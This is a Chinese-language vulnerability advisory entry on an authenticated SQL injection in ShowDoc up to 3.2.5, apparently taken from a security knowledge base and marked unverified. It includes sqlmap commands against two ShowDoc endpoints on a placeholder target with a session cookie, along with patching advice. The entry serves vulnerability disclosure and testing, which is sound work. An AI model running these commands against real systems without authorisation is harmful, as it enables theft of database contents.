---
title: ShowDoc SQL注入漏洞
severity: high
product: showdoc
versions: "<= 3.2.5"
ports: 80, 4999
keywords: SHOWDOC-3.2.5-SQLI, sqli, 需要认证, ShowDoc, showdoc
entry: 登录 ShowDoc
verified: false
sources: WgpSec AboutSecurity · Vuln/middleware/showdoc/SHOWDOC-3.2.5-SQLI.md
---

## 指纹

- ShowDoc

## 漏洞描述

ShowDoc 是一个开源的在线共享文档工具。在 <= 3.2.5 版本中存在 SQL 注入漏洞，攻击者可以通过构造恶意请求获取数据库敏感信息。

## 影响版本

- ShowDoc <= 3.2.5

## 前置条件

- 需要认证（部分接口可能未授权）

## 利用步骤

1. 登录 ShowDoc
2. 构造 SQL 注入 payload 进行攻击

## Payload

```bash
# 示例 SQL 注入 payload
sqlmap -u "http://target/index.php?s=/home/page/uploadImg" --cookie="PHPSESSID=xxx" --level=3
```

## 验证方法

```bash
# 使用 sqlmap 检测
sqlmap -u "http://target/index.php?s=/api/item/list" --cookie="PHPSESSID=xxx" --batch
```

## 修复建议

1. 升级 ShowDoc 至最新版本
2. 对用户输入进行严格过滤和参数化查询
3. 升级到更新版本的 ShowDoc

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/middleware/showdoc/SHOWDOC-3.2.5-SQLI.md`
